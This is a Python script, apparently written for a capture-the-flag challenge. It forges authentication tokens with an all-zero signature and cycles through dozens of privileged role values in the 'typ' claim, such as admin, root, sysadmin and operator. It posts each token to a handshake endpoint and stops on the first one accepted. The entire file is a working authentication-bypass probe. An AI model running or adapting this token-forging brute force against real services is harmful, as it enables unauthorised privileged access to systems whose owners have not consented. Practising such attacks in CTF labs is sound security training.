#!/usr/bin/env python3
"""Sweep typ claim values with an invalid signature (zero32) to find any type that bypasses HMAC."""
import sys, json, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
def hs(tok):
    return gw.http_post_json("/api/transport/handshake", {"guest_token": tok, "client_pub": mkpub()})

def main():
    now = int(time.time())
    TYPS = ["admin", "ops", "service", "internal", "system", "root", "superuser", "staff", "reviewer",
            "reviewer_operator", "operator_access", "oa", "gw", "gateway", "transport", "control",
            "debug", "monitor", "telemetry", "ingest", "writer", "readonly", "read_only", "observer",
            "auditor", "noc", "oncall", "sre", "netops", "secops", "platform", "dbre", "bot", "machine",
            "daemon", "sys", "sysadmin", "operator", "", None]
    n = 0
    for typ in TYPS:
        claims = {"typ": typ, "sub": "operator", "iat": now}
        p = json.dumps(claims, separators=(",", ":")).encode()
        tok = b64u(p) + "." + b64u(b"\x00" * 32)
        st, hd, b = hs(tok)
        n += 1
        if st == 200:
            print("HIT!!!", repr(typ), tok, flush=True); break
        time.sleep(0.55)
        if n % 10 == 0: print("progress", n, flush=True)
    print("DONE n", n, flush=True)

if __name__ == '__main__':
    main()
